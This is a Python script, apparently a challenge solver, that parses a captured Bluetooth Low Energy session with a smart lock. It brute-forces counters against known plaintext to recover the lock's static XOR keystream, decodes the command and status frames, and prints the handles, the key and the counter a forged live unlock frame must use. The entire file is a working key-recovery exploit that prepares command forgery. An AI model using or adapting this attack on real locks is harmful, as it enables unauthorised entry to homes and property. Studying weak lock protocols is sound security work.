#!/usr/bin/env python3
import os
import sys
import zlib

CAPTURE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "capture-1.pcap")

# ATT opcodes we care about
OP_READ_RESP = 0x0B
OP_WRITE_REQ = 0x12
OP_NOTIFY = 0x1B
OP_READ_REQ = 0x0A

FRAME_LEN = 11
OPCODE_OPEN = 0x01
OPCODE_LOCK = 0x02
STATUS_OK = 0x00


def crc_over(body7: bytes) -> int:
    return zlib.crc32(body7) & 0xFFFFFFFF


def build_plaintext(opcode: int, counter: int, challenge: bytes) -> bytes:
    body = bytes([opcode]) + counter.to_bytes(2, "little") + challenge
    return body + crc_over(body).to_bytes(4, "little")


def parse_capture(path: str):
    from scapy.all import rdpcap
    from scapy.layers.bluetooth import ATT_Hdr

    pkts = rdpcap(path)
    handles = {}          # role -> handle
    txns = []             # list of dicts: read_counter, challenge, cmd_ct, status_ct
    cur = None

    for p in pkts:
        if not p.haslayer(ATT_Hdr):
            continue
        att = p[ATT_Hdr]
        op = att.opcode
        pl = att.payload
        hdl = getattr(pl, "gatt_handle", None)
        if hdl is None:
            hdl = getattr(pl, "handle", None)
        val = getattr(pl, "value", None)
        if val is None:
            val = getattr(pl, "data", None)
        val = bytes(val) if isinstance(val, (bytes, bytearray)) else None

        if op == OP_READ_REQ:
            # start of a new connection transaction
            if cur:
                txns.append(cur)
            cur = {"read_handle": hdl}
            handles["counter_read"] = hdl
        elif op == OP_READ_RESP and cur is not None:
            cur["read_counter"] = int.from_bytes(val[:2], "little")
        elif op == OP_NOTIFY and len(val) == 4:
            # 4-byte notification = challenge
            handles["challenge_notify"] = hdl
            if cur is not None:
                cur["challenge"] = val
        elif op == OP_WRITE_REQ and len(val) == FRAME_LEN:
            # 11-byte write = command frame
            handles["command_write"] = hdl
            if cur is not None:
                cur["cmd_ct"] = val
        elif op == OP_NOTIFY and len(val) == FRAME_LEN:
            # 11-byte notification = status frame
            handles["status_notify"] = hdl
            if cur is not None:
                cur["status_ct"] = val
    if cur:
        txns.append(cur)
    # keep only complete transactions
    txns = [t for t in txns if {"challenge", "cmd_ct", "status_ct"} <= t.keys()]
    return handles, txns


def recover_key(txns) -> bytes:
    key = _recover_from_transactions(txns)
    for t in txns:
        assert _validate(t, key), "key failed to validate on a transaction"
    return key


COUNTER_WINDOW = 16


def _recover_from_transactions(txns) -> bytes:
    t0 = txns[0]
    base0 = t0.get("read_counter", 0)
    survivors = []
    for op in (OPCODE_OPEN, OPCODE_LOCK):
        for counter in range(base0, base0 + COUNTER_WINDOW + 1):
            pt = build_plaintext(op, counter, t0["challenge"])
            key = bytes(a ^ b for a, b in zip(pt, t0["cmd_ct"]))
            if not all(_validate(t, key) for t in txns):
                continue
            if not _counters_plausible(txns, key):
                continue
            if key not in survivors:
                survivors.append(key)
    if not survivors:
        raise RuntimeError("could not recover key")
    ranked = sorted(survivors, key=lambda k: _total_offset(txns, k))
    best = ranked[0]
    if len(ranked) > 1 and _total_offset(txns, ranked[1]) == _total_offset(txns, best):
        raise RuntimeError("ambiguous key: " + ", ".join(k.hex() for k in ranked))
    return best


def _total_offset(txns, key: bytes) -> int:
    total = 0
    for t in txns:
        base = t.get("read_counter", 0)
        pt = bytes(a ^ b for a, b in zip(t["cmd_ct"], key))
        total += int.from_bytes(pt[1:3], "little") - base
    return total


def _counters_plausible(txns, key: bytes) -> bool:
    for t in txns:
        base = t.get("read_counter", 0)
        for ct in (t["cmd_ct"], t["status_ct"]):
            pt = bytes(a ^ b for a, b in zip(ct, key))
            ctr = int.from_bytes(pt[1:3], "little")
            if not (base <= ctr <= base + COUNTER_WINDOW):
                return False
    return True


def _validate(t, key: bytes) -> bool:
    cmd = bytes(a ^ b for a, b in zip(t["cmd_ct"], key))
    if crc_over(cmd[:7]) != int.from_bytes(cmd[7:11], "little"):
        return False
    if cmd[0] not in (OPCODE_OPEN, OPCODE_LOCK):
        return False
    sta = bytes(a ^ b for a, b in zip(t["status_ct"], key))
    if crc_over(sta[:7]) != int.from_bytes(sta[7:11], "little"):
        return False
    if sta[0] != STATUS_OK:
        return False
    return True


def decode(ct: bytes, key: bytes):
    pt = bytes(a ^ b for a, b in zip(ct, key))
    return {
        "opcode": pt[0],
        "counter": int.from_bytes(pt[1:3], "little"),
        "challenge": pt[3:7].hex(),
        "crc_ok": crc_over(pt[:7]) == int.from_bytes(pt[7:11], "little"),
    }


def recover(path: str = CAPTURE):
    handles, txns = parse_capture(path)
    key = recover_key(txns)
    max_counter = 0
    decoded = []
    for t in txns:
        c = decode(t["cmd_ct"], key)
        s = decode(t["status_ct"], key)
        decoded.append((t, c, s))
        if s["crc_ok"] and s["opcode"] == STATUS_OK:
            max_counter = max(max_counter, s["counter"])
        if c["crc_ok"]:
            max_counter = max(max_counter, c["counter"])
    return {
        "key": key,
        "handles": handles,
        "max_counter": max_counter,
        "transactions": decoded,
    }


def main():
    path = sys.argv[1] if len(sys.argv) > 1 else CAPTURE
    r = recover(path)
    key = r["key"]
    h = r["handles"]
    print("ATT handles:")
    print(f"  counter read         : {h['counter_read']:#04x}")
    print(f"  challenge notify     : {h['challenge_notify']:#04x}")
    print(f"  command write        : {h['command_write']:#04x}")
    print(f"  status notify        : {h['status_notify']:#04x}")
    print("Frame layout (plaintext, 11 bytes):")
    print("  opcode(1) | counter(2, LE) | challenge(4) | crc32(4, LE)")
    print("  crc32 = zlib.crc32 over first 7 bytes")
    print("  opcode 0x01 = open/unlock, 0x02 = lock ; status 0x00 = success")
    print(f"Recovered XOR keystream: {key.hex()}  ({len(key)} bytes)")
    print(f"Highest counter the lock accepted : {r['max_counter']:#06x} ({r['max_counter']})")
    print(f"Live frames must use counter       > {r['max_counter']} (i.e. >= {r['max_counter']+1})")


if __name__ == "__main__":
    main()
